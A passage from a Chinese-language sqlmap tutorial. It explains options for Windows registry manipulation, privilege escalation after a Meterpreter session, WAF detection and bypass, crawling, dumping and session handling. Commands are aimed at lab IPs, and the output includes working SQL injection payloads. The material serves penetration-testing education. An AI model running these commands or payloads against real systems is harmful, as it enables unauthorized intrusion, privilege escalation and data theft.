Architecture  : x86
Meterpreter   : x86/win32
meterpreter > Server username: NT AUTHORITY\SYSTEM
meterpreter > ipconfig

MS TCP Loopback interface
Hardware MAC: 00:00:00:00:00:00
IP Address : 127.0.0.1
Netmask    : 255.0.0.0

Intel(R) PRO/1000 MT Network Connection
Hardware MAC: 00:0c:29:fc:79:39
IP Address : 192.168.136.129
Netmask    : 255.255.255.0

meterpreter > exit
[*] Meterpreter session 1 closed. Reason: User exit
```

在 Windows 中 Mysql 默认以 SYSTEM 身份运行，但 PostgreSQL 无论是在 Windows 还是在 Linux 中都以低权限的用户 postgres 运行。SQL Server 2000 默认以 SYSTEM 身份运行，但 SQL Server 2005 到 2008 大多数时间以 NETWORK SERVICE 身份运行，少数时候以 LOCAL SERVICE 身份运行。

使用参数`--priv-esc`可以执行 Metasploit 的 getsystem 命令以尝试提升权限。

### Windows 注册表操作

满足以下条件就可以对 Windows 注册表进行操作：

- 目标数据库管理系统是运行在 Windows 上的
- 目标数据库管理系统是 MySQL、PostgreSQL 或微软 SQL Server
- 支持堆查询
- 目标数据库管理系统当前用户有足够的权限

#### 读 Windows 注册表键值

> 参数：`--reg-read`

#### 写 Windows 注册表键值

> 参数：`--reg-add`

#### 删除 Windows 注册表键值

> 参数：`--reg-del`

#### 辅助

> 参数：`--reg-key`、`--reg-value`、`--reg-data` 和`--reg-type`

适当使用上列参数就可以在命令中添加或修改一个 Windows 注册表键值而不用在 Sqlmap 运行时以问答方式提供数据。

- `--reg-key`：指定 Windows 注册表键值的路径
- `--reg-value`：指定 Windows 注册表键值的键
- `--reg-data`：指定 Windows 注册表键值的值
- `--reg-type`：指定 Windows 注册表键值的值的数据类型

下面是一个例子：

```vim
python sqlmap.py -u http://192.168.136.129/sqlmap/pgsql/get_int.aspx?id=1 --reg-add --reg-key="HKEY_LOCAL_MACHINE\SOFTWARE\sqlmap" --reg-value=Test --reg-type=REG_SZ --reg-data=1
```

## 通用选项

### 杂项

#### 从 SQLite 文件中载入 Sqlmap 会话

> 参数：-s

Sqlmap 会自动地为每一个目标创建长久保存的会话 SQLite 文件，该文件统一存储在特定目录（如：`~/.sqlmap/output/`）中，其中保存着恢复会话所需的所有数据。若用户想要明确地指定 SQLite 文件（例如想要将多个目标的数据存储到同一个 SQLite 文件中），可使用此参数。

#### 将 HTTP(S)流量记录到日志文件中

> 参数：-t

该参数后跟一个文件路径，用于将 HTTP(S)请求和响应以文本格式记录到文件中作为日志。这样的日志在调试时是很有用的。

#### 非交互模式

> 参数：`--batch`

使用该参数可以让 Sqlmap 以非交互模式运行，所有要求的输入都会取默认值。

#### 设置字符编码

> 参数：`--charset`

为正确解码数据，Sqlmap 会使用 Web 服务器提供的信息（如 HTTP 头部中字符编码的设置），或是使用第三方库[chardet](https://pypi.python.org/pypi/chardet)来启发式地确定字符编码。

可以使用参数`--charset`来指定字符编码，如`--charset=GBK`。

#### 从目标 URL 开始爬取目标站点

> 参数：`--crawl`

Sqlmap 可以从目标 URL 开始爬取目标站点并收集可能存在漏洞的 URL。使用该参数还需要设置爬取深度，深度是相对于开始爬取的目标 URL 而言的。只有所有新链接都被递归地访问过后才算爬取结束。建议该参数与`--delay`配合使用。

下例的目标的 MySQL：

```stylus
python sqlmap.py -u "http://192.168.21.128/sqlmap/mysql/" --batch --crawl=3
```

部分输出如下：

```stylus
[xx:xx:53] [INFO] starting crawler
[xx:xx:53] [INFO] searching for links with depth 1
[xx:xx:53] [WARNING] running in a single-thread mode. This could take a while
[xx:xx:53] [INFO] searching for links with depth 2
[xx:xx:54] [INFO] heuristics detected web page charset 'ascii'
[xx:xx:00] [INFO] 42/56 links visited (75%)
```

参数：`--crawl-exclude`

在此参数后跟一个正则表达式可以排除不想爬取的 URL。若 URL 匹配正则，则不被爬取。如用`--crawl-exclude=logout`来排除所有含有字符串`logout`的 URL。

#### 设置输出 CSV 文件中的分隔符

> 参数：`--csv-del`

当数据被输出到 CSV 文件（`--dump-format=CSV`）时，默认以`,`分隔，可以使用此参数指定分隔符。如：`--csv-del=";"`。

#### 数据库管理系统认证凭据

> 参数：--dbms-cred

在某些情况下由于数据库管理系统当前用户权限较低从而导致动作执行失败，此时可以用此参数提供 admin 用户认证凭据，Sqlmap 就会对执行失败的部分特地使用`run as`机制（如：微软 SQL Server 的 OPENROWSET）以 admin 用户身份重新执行失败的动作。当然，得知道 admin 用户认证凭据才行。

#### 数据输出格式

> 参数：--dump-format

Sqlmap 对列举的数据有三种不同的输出格式：CSV、HTML 和 SQLITE。默认为 CSV 格式，每个数据表都被保存到一个文本文件中，一行是一条记录，以逗号分隔（或是用`--csv-del`指定分隔符）。选择 HTML 格式，所有数据被保存在一个 HTML 文件中，数据存放在一个个 table 中。选择 SQLITE 格式，所有数据被保存在一个 SQLITE 文件中，SQLITE 中表名和结构会和原表相同。

#### 估计完成时间

> 参数：--eta

该参数用于显示估计的完成时间。下例是目标为 Oracle 的布尔型盲注：

```stylus
python sqlmap.py -u "http://192.168.136.131/sqlmap/oracle/get_int_bool.php?id=1" -b --eta
```

部分输出如下：

```inform7
[hh:mm:01] [INFO] the back-end DBMS is Oracle
[hh:mm:01] [INFO] fetching banner
[hh:mm:01] [INFO] retrieving the length of query output
[hh:mm:01] [INFO] retrieved: 64
17% [========>                                           ] 11/64

Then:

100% [===================================================] 64/64
[hh:mm:53] [INFO] retrieved: Oracle Database 10g Enterprise Edition Release 10.2.0.1.0 - Prod

web application technology: PHP 5.2.6, Apache 2.2.9
back-end DBMS: Oracle
banner:
'Oracle Database 10g Enterprise Edition Release 10.2.0.1.0 - Prod'
```

如你所见，Sqlmap 先计算查询输出的长度，然后估计完成时间，最后显示百分比进度条并统计已经接受的数据。

#### 刷新会话文件

> 参数：`--flush-session`

使用该参数可以刷新会话文件，以避免 Sqlmap 默认的缓存机制可能造成的一些问题。使用该参数的前提是真正理解会话文件的概念。另外一个可行的方法是手工删除会话文件。

#### 解析和测试表单输入字段

> 参数：`--forms`

除了用`-r`和`--data`来测试表单数据是否存在注入点外，还可以使用参数`--forms`来测试表单数据是否存在注入点。

同时使用参数`--forms`和`-u`，Sqlmap 会解析目标 URL（`-u`指定的那个 URL）返回页面中的表单，测试表单是否有注入点，而不对目标 URL 进行注入测试。

#### 忽略会话文件中的查询结果

> 参数：-fresh-queries

使用此参数用于忽略会话文件中的查询结果重新执行查询。

#### 对返回结果使用 HEX 函数

> 参数：`--hex`

非 ASCII 数据很容易在传输时出错，使用 hex 函数可以将目标数据库中数据以十六进制返回。

下例的目标是 PostgreSQL：

```stylus
python sqlmap.py -u "http://192.168.48.130/sqlmap/pgsql/get_int.php?id=1" --banner --hex -v 3 --parse-errors
```

部分输出如下所示：

```pgsql
[xx:xx:14] [INFO] fetching banner
[xx:xx:14] [PAYLOAD] 1 AND 5849=CAST((CHR(58)||CHR(118)||CHR(116)||CHR(106)||CHR
(58))||(ENCODE(CONVERT_TO((COALESCE(CAST(VERSION() AS CHARACTER(10000)),(CHR(32)))),(CHR(85)||CHR(84)||CHR(70)||CHR(56))),(CHR(72)||CHR(69)||CHR(88))))::text||(CHR(58)||CHR(110)||CHR(120)||CHR(98)||CHR(58)) AS NUMERIC)
[xx:xx:15] [INFO] parsed error message: 'pg_query() [<a href='function.pg-query'>function.pg-query</a>]: Query failed: ERROR: invalid input syntax for type numeric: ":vtj:506f737467726553514c20382e332e39206f6e20693438362d70632d6c696e75782d676e752c20636f6d70696c656420627920474343206763632d342e332e7265616c202844656269616e2032e332e322d312e312920342e332e32:nxb:" in <b>/var/www/sqlmap/libs/pgsql.inc.php</b> on line <b>35</b>'
[xx:xx:15] [INFO] retrieved: PostgreSQL 8.3.9 on i486-pc-linux-gnu, compiled by
GCC gcc-4.3.real (Debian 4.3.2-1.1) 4.3.2
```

#### 指定输出目录路径

> 参数：`--output-dir`

Sqlmap 默认将会话文件和结果文件保存到某个子目录 output 中，可以使用此参数指定输出目录，如：`--output-dir=/tmp`。

#### 从响应中解析 DBMS 的错误信息

> 参数：`--parse-errors`

若是 Web 应用被配置成 Debug 模式则很可能在 HTTP 响应页面中显示 SQL 错误信息。这些错误信息对于理解某操作失败的原因是很有用的。例如因为权限不足导致的失败错误信息是类似这样的：`Access denied for user`。

下例的目标是微软 SQL Server：

```stylus
python sqlmap.py -u "http://192.168.21.129/sqlmap/mssql/iis/get_int.asp?id=1" --parse-errors
```

部分输出如下所示：

```stata
[xx:xx:17] [INFO] ORDER BY technique seems to be usable. This should reduce the timeneeded to find the right number of query columns. Automatically extending the rangefor current UNION query injection technique test
[xx:xx:17] [INFO] parsed error message: 'Microsoft OLE DB Provider for ODBC Drivers (0x80040E14)
[Microsoft][ODBC SQL Server Driver][SQL Server]The ORDER BY position number 10 is out of range of the number of items in the select list.
<b>/sqlmap/mssql/iis/get_int.asp, line 27</b>'
[xx:xx:17] [INFO] parsed error message: 'Microsoft OLE DB Provider for ODBC Drivers (0x80040E14)
[Microsoft][ODBC SQL Server Driver][SQL Server]The ORDER BY position number 6 is out of range of the number of items in the select list.
<b>/sqlmap/mssql/iis/get_int.asp, line 27</b>'
[xx:xx:17] [INFO] parsed error message: 'Microsoft OLE DB Provider for ODBC Drivers (0x80040E14)
[Microsoft][ODBC SQL Server Driver][SQL Server]The ORDER BY position number 4 is out of range of the number of items in the select list.
<b>/sqlmap/mssql/iis/get_int.asp, line 27</b>'
[xx:xx:17] [INFO] target URL appears to have 3 columns in query
```

#### 指定中轴列

> 参数：`--pivot-column`

有时（如在微软 SQL Server、Sybase 和 SAP MaxDB 中）由于缺乏类似机制不可以直接使用偏移 m,n 的方式列举数据表记录。在这种情况下，Sqlmap 通过确定最适合的中轴列（最独特的值）来列举数据，中轴列的值稍后用于检索其他列值。

如果自动选择失败就需要使用该参数手动指定中轴列，如：`--pivot-column=id`。

#### 保存选项到配置文件中

> 参数：`--save`

使用该参数可以保存 Sqlmap 命令行参数到配置文件中，该文件可编辑并且可以使用参数`-c`加载。配置文件是 INI 格式的。

#### 升级 Sqlmap

> 参数：`--update`

使用此参数可以升级 Sqlmap，显然，需要能够连接互联网。万一执行失败，可以在 Sqlmap 安装目录中执行`git pull`来升级 Sqlmap。在 Windows 中没有 git 命令可以使用[SmartGit](http://www.syntevo.com/smartgit/)之类的 git 客户端。

实际上`--update`和`git pull`以同样的方式升级 Sqlmap，都是从[git 仓库](https://github.com/sqlmapproject/sqlmap.git)中获取最新源代码。

强烈建议在报告 bug 前先升级 Sqlmap。

#### 使用简写

参数：-z

有些参数组合是被经常用到的，如`--batch --random-agent --ignore-proxy --technique=BEU`，这样写一大串很不好看，在 Sqlmap 中，提供了一种简写的方式来缩短命令长度。

利用参数`-z`，每个参数都可以只写前几个字母，如`--batch`可以简写为`bat`。简写的原则是能够有所区别、对应的参数唯一就行。各个参数用逗号隔开。如：

```stylus
python sqlmap.py --batch --random-agent --ignore-proxy --technique=BEU -u "www.target.com/vuln.php?id=1"
```

可以简写为：

```vim
python sqlmap.py -z "bat,randoma,ign,tec=BEU" -u "www.target.com/vuln.php?id=1"
```

再如：

```stylus
python sqlmap.py --ignore-proxy --flush-session --technique=U --dump -D testdb -T users -u "www.target.com/vuln.php?id=1"
```

可以简写为：

```vim
python sqlmap.py -z "ign,flu,bat,tec=U,dump,D=testdb,T=users" -u "www.target.com/vuln.php?id=1"
```

#### 在成功检测到注入点时报警

> 参数：`--alert`

该参数用于在找到新的注入点时发出警报，后跟一个用于发出警报的命令，如：

```haskell
python sqlmap.py -r data.txt `--alert "notify-send '找到漏洞了'"`
```

部分输出如下：

```routeros
[18:59:36] [INFO] GET parameter 'couno' appears to be 'OR boolean-based blind - WHERE or HAVING clause (MySQL comment) (NOT)' injectable (with --not-string="001")
[18:59:36] [INFO] executing alerting shell command(s) ('notify-send '找到漏洞了'')12
```

上例中用于发出警报的命令是 Ubuntu 中的 notify-send 命令。

#### 设置问题的回答

> 参数：`--answers`

使用`--batch`以非交互模式运行时所有问题都以按默认值作为回答。有时不想以默认值为答案又想使用非交互模式，此时可以使用参数`--answers`对特定问题进行回答，若回答多个问题，以逗号分隔。如：

```stylus
python sqlmap.py -u "http://192.168.22.128/sqlmap/mysql/get_int.php?id=1" --technique=E --answers="extending=N" --batch
```

部分输出如下：

```pgsql
[xx:xx:56] [INFO] testing for SQL injection on GET parameter 'id' heuristic (parsing) test showed that the back-end DBMS could be 'MySQL'. Do you want to skip test payloads specific for other DBMSes? [Y/n] Y
[xx:xx:56] [INFO] do you want to include all tests for 'MySQL' extending provided level (1) and risk (1)? [Y/n] N
```

#### 在成功检测到注入点时发出`嘟`声

> 参数：`--beep`

使用此参数可以在成功检测到注入点时发出`嘟`声。使用`-m`从日志文件中检测大量网站时该参数会格外有用。

#### 检查依赖

> 参数：`--dependencies`

Sqlmap 的有些功能依赖第三方库，在用到时发现没有这些库会报错退出。使用此参数可以检查依赖的第三方库是否安装，如：

```stylus
python sqlmap.py --dependencies
```

部分输出如下：

```oxygene
[*] starting at 19:16:05

[19:16:05] [WARNING] sqlmap requires 'python-kinterbasdb' third-party library in order to directly connect to the DBMS 'Firebird'. Download from http://kinterbasdb.sourceforge.net/
[19:16:05] [WARNING] sqlmap requires 'python-pymssql' third-party library in order to directly connect to the DBMS 'Sybase'. Download from https://github.com/pymssql/pymssql
[19:16:05] [WARNING] sqlmap requires 'python cx_Oracle' third-party library in order to directly connect to the DBMS 'Oracle'. Download from http://cx-oracle.sourceforge.net/
[19:16:05] [WARNING] sqlmap requires 'python-psycopg2' third-party library in order to directly connect to the DBMS 'PostgreSQL'. Download from http://initd.org/psycopg/
[19:16:05] [WARNING] sqlmap requires 'python ibm-db' third-party library in order to directly connect to the DBMS 'IBM DB2'. Download from https://github.com/ibmdb/python-ibmdb
[19:16:05] [WARNING] sqlmap requires 'python jaydebeapi & python-jpype' third-party library in order to directly connect to the DBMS 'HSQLDB'. Download from https://pypi.python.org/pypi/JayDeBeApi/ & http://jpype.sourceforge.net/
[19:16:05] [WARNING] sqlmap requires 'python ibm-db' third-party library in order to directly connect to the DBMS 'Informix'. Download from https://github.com/ibmdb/python-ibmdb
[19:16:05] [WARNING] sqlmap requires 'python-pyodbc' third-party library in order to directly connect to the DBMS 'Microsoft Access'. Download from https://github.com/mkleehammer/pyodbc
[19:16:05] [WARNING] sqlmap requires 'python-pymssql' third-party library in order to directly connect to the DBMS 'Microsoft SQL Server'. Download from https://github.com/pymssql/pymssql
[19:16:05] [WARNING] sqlmap requires 'python-impacket' third-party library for out-of-band takeover feature. Download from http://code.google.com/p/impacket/
[19:16:05] [WARNING] sqlmap requires 'python-ntlm' third-party library if you plan to attack a web application behind NTLM authentication. Download from http://code.google.com/p/python-ntlm/
[19:16:05] [WARNING] sqlmap requires 'websocket-client' third-party library if you plan to attack a web application using WebSocket. Download from https://pypi.python.org/pypi/websocket-client/

[*] shutting down at 19:16:05
```

可以看到我缺少的主要是用于连接数据库的第三方库。

#### 关闭彩色输出

> 参数：`--disable-coloring`

#### 指定使用 Google dork 结果的某页

> 参数：`--gpage`

使用参数`-g`时默认默认选择 Google dork 结果的前 100 条做注入测试。结合使用此参数，可以指定使用 Google dork 结果的某页。

#### 使用 HTTP 参数污染

> 参数：`--hpp`

HTTP 参数污染是绕过 WAF/IPS/IDS 的一种技术，详情见[此处](https://www.imperva.com/resources/glossary?term=http_parameter_pollution)。这一技术针对 ASP/IIS 和 ASP.NET/IIS 平台尤其有效。如果怀疑目标受 WAF/IPS/IDS 保护，可以尝试用此参数进行绕过。

#### 彻底检测 WAF/IPS/IDS

> 参数：`--identify-waf`

Sqlmap 可以识别 WAF/IPS/IDS 以便用户进行针对性操作（如：添加`--tamper`）。目前 Sqlmap 支持检测 30 多种不同的 WAF/IPS/IDS，如 Airlock 和 Barracuda WAF 等。检测 WAF 的脚本可以在安装目录的 waf 目录中找到。

下例的目标是 MySQL，受 ModSecurity WAF 保护：

```stylus
python sqlmap.py -u "http://192.168.21.128/sqlmap/mysql/get_int.php?id=1" --identify-waf -v 3
```

部分输出如下：

```routeros
[xx:xx:23] [INFO] testing connection to the target URL
[xx:xx:23] [INFO] heuristics detected web page charset 'ascii'
[xx:xx:23] [INFO] using WAF scripts to detect backend WAF/IPS/IDS protection
[xx:xx:23] [DEBUG] checking for WAF/IDS/IPS product 'USP Secure Entry Server (United Security Providers)'[xx:xx:23] [DEBUG] checking for WAF/IDS/IPS product 'BinarySEC Web Application Firewall (BinarySEC)'
[xx:xx:23] [DEBUG] checking for WAF/IDS/IPS product 'NetContinuum Web Application Firewall (NetContinuum/Barracuda Networks)'
[xx:xx:23] [DEBUG] checking for WAF/IDS/IPS product 'Hyperguard Web Application Firewall (art of defence Inc.)'
[xx:xx:23] [DEBUG] checking for WAF/IDS/IPS product 'Cisco ACE XML Gateway (Cisco Systems)'
[xx:xx:23] [DEBUG] checking for WAF/IDS/IPS product 'TrafficShield (F5 Networks)'
[xx:xx:23] [DEBUG] checking for WAF/IDS/IPS product 'Teros/Citrix Application Firewall Enterprise (Teros/Citrix Systems)'
[xx:xx:23] [DEBUG] checking for WAF/IDS/IPS product 'KONA Security Solutions (Akamai Technologies)'
[xx:xx:23] [DEBUG] checking for WAF/IDS/IPS product 'Incapsula Web Application Firewall (Incapsula/Imperva)'
[xx:xx:23] [DEBUG] checking for WAF/IDS/IPS product 'CloudFlare Web Application Firewall (CloudFlare)'
[xx:xx:23] [DEBUG] checking for WAF/IDS/IPS product 'Barracuda Web Application Firewall (Barracuda Networks)'
[xx:xx:23] [DEBUG] checking for WAF/IDS/IPS product 'webApp.secure (webScurity)'
[xx:xx:23] [DEBUG] checking for WAF/IDS/IPS product 'Proventia Web Application Security (IBM)'
[xx:xx:23] [DEBUG] declared web page charset 'iso-8859-1'
[xx:xx:23] [DEBUG] page not found (404)
[xx:xx:23] [DEBUG] checking for WAF/IDS/IPS product 'KS-WAF (Knownsec)'
[xx:xx:23] [DEBUG] checking for WAF/IDS/IPS product 'NetScaler (Citrix Systems)'
[xx:xx:23] [DEBUG] checking for WAF/IDS/IPS product 'Jiasule Web Application Firewall (Jiasule)'
[xx:xx:23] [DEBUG] checking for WAF/IDS/IPS product 'WebKnight Application Firewall (AQTRONIX)'
[xx:xx:23] [DEBUG] checking for WAF/IDS/IPS product 'AppWall (Radware)'
[xx:xx:23] [DEBUG] checking for WAF/IDS/IPS product 'ModSecurity: Open Source Web Application Firewall (Trustwave)'
[xx:xx:23] [CRITICAL] WAF/IDS/IPS identified 'ModSecurity: Open Source Web Application Firewall (Trustwave)'. Please consider usage of tamper scripts (option '--tamper')
```

> 参数：`--skip-waf`

默认地 Sqlmap 会发送虚假的 SQL 注入 playload 以试探目标是否有保护措施。如有任何问题，用户可以使用参数`--skip-waf`来禁用这一技术。

#### 模仿智能手机

参数：`--mobile`

有些网站对智能手机和桌面环境的返回是不同的。当需要测试这种网站的智能手机页面时可以设置一个智能手机的 User-Agent，或者更简单地，使用此参数，Sqlmap 会在执行时询问要模仿成流行的手机中的哪种，如：

```csharp
$ python sqlmap.py -u "http://www.target.com/vuln.php?id=1" --mobile
[...]
which smartphone do you want sqlmap to imitate through HTTP User-Agent header?
[1] Apple iPhone 4s (default)
[2] BlackBerry 9900
[3] Google Nexus 7
[4] HP iPAQ 6365
[5] HTC Sensation
[6] Nokia N97
[7] Samsung Galaxy S
> 1
[...]
```

#### 离线模式（仅仅使用会话数据）

> 参数：`--offline`

添加此参数，Sqlmap 将仅仅使用以前存储的会话数据做测试而不向目标发送任何数据包。

#### 在 Google dork 中展示页面权重

> 参数：`--page-rank`

与参数`-g`一起使用，这会使 Sqlmap 向 Google 发起更多的请求并展示页面权重。

#### 从输出目录中安全移除所有内容

> 参数：`--purge-output`

当用户想要安全地删除输出目录中的所有内容时使用此参数。所谓安全删除，不仅仅是删除，而是在删除前先用随机数据覆盖原有数据，甚至对文件名和目录名也进行重命名以覆盖旧名称，所有覆盖工作完成后才执行删除。最后，输出目录中会一无所有。如：

```stylus
python sqlmap.py --purge-output -v 3
```

部分输出如下：

```prolog
[*] starting at 19:51:36

[19:51:36] [DEBUG] cleaning up configuration parameters
[19:51:36] [INFO] purging content of directory '/home/werner/.sqlmap/output'...
[19:51:36] [DEBUG] changing file attributes
[19:51:36] [DEBUG] writing random data to files
[19:51:36] [DEBUG] truncating files
[19:51:36] [DEBUG] renaming filenames to random values
[19:51:36] [DEBUG] renaming directory names to random values
[19:51:36] [DEBUG] deleting the whole directory tree

[*] shutting down at 19:51:36
```

#### 快速扫描

> 参数：`--smart`

当有大量 URL 要进行测试（如：`-m`），目的是尽快找出其中存在的某些注入点而有所遗漏也没有关系时可以使用`--smart`进行正向启发式扫描。此时只有让数据库管理系统报错的参数才会做进一步测试，其余 URL 均被跳过。如：

```routeros
$ python sqlmap.py -u "http://192.168.21.128/sqlmap/mysql/get_int.php?ca=17&user=foo&id=1" --batch --smart
[...]
[xx:xx:14] [INFO] testing if GET parameter 'ca' is dynamic
[xx:xx:14] [WARNING] GET parameter 'ca' does not appear dynamic
[xx:xx:14] [WARNING] heuristic (basic) test shows that GET parameter 'ca' might not be injectable
[xx:xx:14] [INFO] skipping GET parameter 'ca'
[xx:xx:14] [INFO] testing if GET parameter 'user' is dynamic
[xx:xx:14] [WARNING] GET parameter 'user' does not appear dynamic
[xx:xx:14] [WARNING] heuristic (basic) test shows that GET parameter 'user' might not be injectable
[xx:xx:14] [INFO] skipping GET parameter 'user'
[xx:xx:14] [INFO] testing if GET parameter 'id' is dynamic
[xx:xx:14] [INFO] confirming that GET parameter 'id' is dynamic
[xx:xx:14] [INFO] GET parameter 'id' is dynamic
[xx:xx:14] [WARNING] reflective value(s) found and filtering out
[xx:xx:14] [INFO] heuristic (basic) test shows that GET parameter 'id' might be
injectable (possible DBMS: 'MySQL')
[xx:xx:14] [INFO] testing for SQL injection on GET parameter 'id' heuristic (parsing) test showed that the back-end DBMS could be 'MySQL'. Do you want to skip test payloads specific for other DBMSes? [Y/n] Y
do you want to include all tests for 'MySQL' extending provided level (1) and risk (1)? [Y/n] Y
[xx:xx:14] [INFO] testing 'AND boolean-based blind - WHERE or HAVING clause'
[xx:xx:14] [INFO] GET parameter 'id' is 'AND boolean-based blind - WHERE or HAVING clause' injectable
[xx:xx:14] [INFO] testing 'MySQL >= 5.0 AND error-based - WHERE or HAVING clause'
[xx:xx:14] [INFO] GET parameter 'id' is 'MySQL >= 5.0 AND error-based - WHERE or HAVING clause' injectable
[xx:xx:14] [INFO] testing 'MySQL inline queries'
[xx:xx:14] [INFO] testing 'MySQL > 5.0.11 stacked queries'
[xx:xx:14] [INFO] testing 'MySQL < 5.0.12 stacked queries (heavy query)'
[xx:xx:14] [INFO] testing 'MySQL > 5.0.11 AND time-based blind'
[xx:xx:24] [INFO] GET parameter 'id' is 'MySQL > 5.0.11 AND time-based blind' injectable
[xx:xx:24] [INFO] testing 'MySQL UNION query (NULL) - 1 to 20 columns'
[xx:xx:24] [INFO] automatically extending ranges for UNION query injection technique tests as there is at least one other potential injection technique found
[xx:xx:24] [INFO] ORDER BY technique seems to be usable. This should reduce the
time needed to find the right number of query columns. Automatically extending the range for current UNION query injection technique test
[xx:xx:24] [INFO] target URL appears to have 3 columns in query
[xx:xx:24] [INFO] GET parameter 'id' is 'MySQL UNION query (NULL) - 1 to 20 columns' injectable
[...]
```

#### 通过关键词使用或跳过 payload

> 参数：`--test-filter`

若只想使用包含关键词`ROW`的 payload 可使用参数`--test-filter=ROW`。下面是以 Mysql 为目标的例子：

```stylus
python sqlmap.py -u "http://192.168.21.128/sqlmap/mysql/get_int.php?id=1" --batch --test-filter=ROW
```

部分输出如下：

```sql
[xx:xx:39] [INFO] GET parameter ’id’ is dynamic
[xx:xx:39] [WARNING] reflective value(s) found and filtering out
[xx:xx:39] [INFO] heuristic (basic) test shows that GET parameter ’id’ might be injectable (possible DBMS: ’MySQL’)
[xx:xx:39] [INFO] testing for SQL injection on GET parameter ’id’
[xx:xx:39] [INFO] testing ’MySQL >= 4.1 AND error-based - WHERE or HAVING clause’
[xx:xx:39] [INFO] GET parameter ’id’ is ’MySQL >= 4.1 AND error-based - WHERE or HAVING clause’ injectable GET parameter ’id’ is vulnerable. Do you want to keep testing the others (if any)? [y/N] N
sqlmap identified the following injection points with a total of 3 HTTP(s) requests:
---
Place: GET
Parameter: id
    Type: error-based
    Title: MySQL >= 4.1 AND error-based - WHERE or HAVING clause
    Payload: id=1 AND ROW(4959,4971)>(SELECT COUNT(*),CONCAT(0x3a6d70623a,(SELECT (CASE WHEN (4959=4959) THEN 1 ELSE 0 END)),0x3a6b7a653a,FLOOR(RAND(0)*2))x FROM (SELECT 4706 UNION SELECT 3536 UNION SELECT 7442 UNION SELECT 3470)a GROUP BY x)
---
```

> 参数：`--test-skip`

若不想使用包含关键词`BENCHMARK`的 payload 可使用参数`--test-skip=BENCHMARK`。

#### 交互式 Sqlmap Shell

> 参数：`--sqlmap-shell`

使用此参数可以打开一个交互式的 Sqlmap Shell，支持历史记录。如：

```gherkin
werner@Yasser:~$ sqlmap --sqlmap-shell
        ___
       __H__
 ___ ___[.]_____ ___ ___  {1.1.10#stable}
|_ -| . ["]     | .'| . |
|___|_  [(]_|_|_|__,|  _|
      |_|V          |_|   http://sqlmap.org

sqlmap-shell> -u "192.168.56.102"
[!] legal disclaimer: Usage of sqlmap for attacking targets without prior mutual consent is illegal. It is the end user's responsibility to obey all applicable local, state and federal laws. Developers assume no liability and are not responsible for any misuse or damage caused by this program

[*] starting at 20:22:46

[20:22:46] [INFO] testing connection to the target URL
[20:22:46] [INFO] checking if the target is protected by some kind of WAF/IPS/IDS
[20:22:46] [INFO] testing if the target URL is stable
[20:22:47] [INFO] target URL is stable
[20:22:47] [CRITICAL] no parameter(s) found for testing in the provided data (e.g. GET parameter 'id' in 'www.site.com/index.php?id=1')

[*] shutting down at 20:22:47

        ___
       __H__
 ___ ___[.]_____ ___ ___  {1.1.10#stable}
|_ -| . ["]     | .'| . |
|___|_  [(]_|_|_|__,|  _|
      |_|V          |_|   http://sqlmap.org

sqlmap-shell> exit
```

# 个人使用经验

1. sqlmap 一般使用 `and` 做连接符, 因为 `or` 比较危险(比如注入点在 insert 或者 update 或者 delete), 这也是为啥有 `--risk` 参数的原因.
2. sqlmap 的参数 `--regexp` 用于区分不同的页面, 使用前提是 url 需要为正常页面, 而且盲注正则表达式. 其他的类似参数如 `--string` 等同理

# 结语

SQLmap 太强大了。据说它不仅的注入本领是一流的，代码也是一流的。有时间我会读一遍它的源码，学习一下一个大型的好工具应该如何去写。

来呀快活呀

![](./images/02.webp)
